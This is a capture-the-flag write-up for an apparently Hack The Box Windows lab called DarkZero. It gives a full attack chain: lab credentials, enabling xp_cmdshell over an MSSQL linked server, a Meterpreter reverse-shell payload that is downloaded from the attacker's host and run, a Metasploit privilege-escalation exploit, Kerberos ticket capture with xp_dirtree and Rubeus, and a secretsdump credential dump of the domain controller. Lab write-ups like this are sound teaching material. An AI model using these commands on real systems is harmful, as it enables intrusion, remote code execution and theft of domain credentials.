# Writeup

## Recon

First is starts with a basic guest access to a MicrosoftSQL Server database.
We can connect to it using the following command:
```shell
impacket-mssqlclient DarkZero/john.w:'RFulUtONCOL!'@$LOCAL_IP -windows-auth
```
After a successful connection, we cat enumerate for possible attack paths on the target machine.
We can see that there is a second server connected and trusted by the server we are currently in:
```shell
SQL (darkzero\john.w  guest@master)> enum_links
- - - < SNIPPET > - - -
useLinked Server    Local Login       Is Self Mapping   Remote Login   
-----------------   ---------------   ---------------   ------------   
DC02.darkzero.ext   darkzero\john.w                 0   dc01_sql_svc   
- - - < SNIPPET > - - -
```

Given this information, we have two servers we can find way to attack.
After more enumeration, we can find the `sp_configure` and `RECONFIGURE` commands are allowed, allowing us to alter the permissions we have on the MSSQL service.
Given that, we can enable the `xp_cmdshell` options, which allows us to execute commands

```SQL
EXEC ('EXEC sp_configure xp_cmdshell, 1') AT [DC02.darkzero.ext];
EXEC ('RECONFIGURE') AT [DC02.darkzero.ext];
```
## Foothold

Given the information and capabilities in the reconnaissance phase, we can attempt a reverse shell connection to the DC02 server:
```shell
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=10.10.15.185 LPORT=5113 -f exe -o ibit-rev.exe
python3 -m http.server -d ./
```
We open up msfconsole and make it ready to receive beacons from the target machine.
```shell
msfconsole -x "use windows/x64/meterpreter/reverse_tcp; set LHOST 10.10.15.185; set LPORT 5113; exploit;"
```
Then on the DC01 MSSQL session:
```shell
SQL (darkzero\john.w  guest@master)> EXEC ('EXEC xp_cmdshell ''powershell -c Invoke-WebRequest http://10.10.15.185:8000/ibit-rev.exe -OutFile C:\Users\Public\ibit-rev.exe & C:\Users\Public\ibit-rev.exe''') AT [DC02.darkzero.ext];
```
We now have a `meterpreter` session open on the target machine for an unprivileged user account.
## Privilege Escalation
---
We can enumerate the system for possible privilege escalation vulnerabilities using the exploit suggester from `msfconsole`, after that it will generate a list of possibly usable exploits, testing them one by one results in discovering a working exploit gaining us `NT Authority` access rights:
```shell
msfconsole -x "use windows/local/cve_2024_30088_authz_basep; set LHOST 10.10.15.185; set LHOST 10.10.15.185; set LPORT 5113; set SESSION 1; exploit"
```
## Lateral Moment

No rabbit-hole in that server seems to lead to a useful result, but we have now a privileged account on DC02 and MSSQL access on DC01, I thought why not attempt a coerced authentication from DC01 to DC02 and potentially force it to expose login information from DC01?
I uploaded `Rubeus` to DC02
```powershell
Invoke-WebRequest http://10.10.15.185:8000/Rubeus.exe -OutFile C:\\Users\\Public\\Rubeus.exe & C:\\Users\\Public\\Rubeus.exe
```
and from DC01's MSSQL service, I discovered the `xp_dirtree`command is also allowed, we can use it to attempt to access a file on DC02 and potentially read the ticket from DC01:
```shell
EXEC xp_dirtree '\\DC02.darkzero.ext\share'
```
Then on Rubeus, we can see that a user's ticket from DC01 have been received:
```shell
- - - < SNIPPET > - - -
  User                  :  DC01$@DARKZERO.HTB
  StartTime             :  10/12/2025 2:06:22 PM
  EndTime               :  10/1/2026 12:06:20 AM
  RenewTill             :  10/6/2026 2:06:20 PM
  Flags                 :  name_canonicalize, pre_authent, renewable, forwarded, forwardable
  Base64EncodedTicket   :
- - - < SNIPPET > - - -
```
We can save this ticket for use with `impacket-secretsdump` to perform a **Pass-The-Hash** attack on DC01:
```shell
cat ./admin | base64 -d > admin.kirbi
impacket-ticketConverter admin.kirbi admin.ccache
export KRB5CCNAME="./admin.ccache"
impacket-secretsdump 'DC01$'@DC01.darkzero.htb -k -no-pass
```
I was having problems related to time syncing, the following commands solved my issue:
```shell
timedatectl set-ntp 0
sudo net time set -S dc01.DARKZERO.HTB
```
## Flags

Finally, we can have the root and user flags along with the end of the **Hard Rated DarkZero Lab** using Evil-WinRM!
```shell
*Evil-WinRM* PS C:\Users\Administrator\Desktop> dir


    Directory: C:\Users\Administrator\Desktop


Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
-ar---          1/5/2026   9:47 AM             34 root.txt
-ar---          1/5/2026   9:47 AM             34 user.txt


```
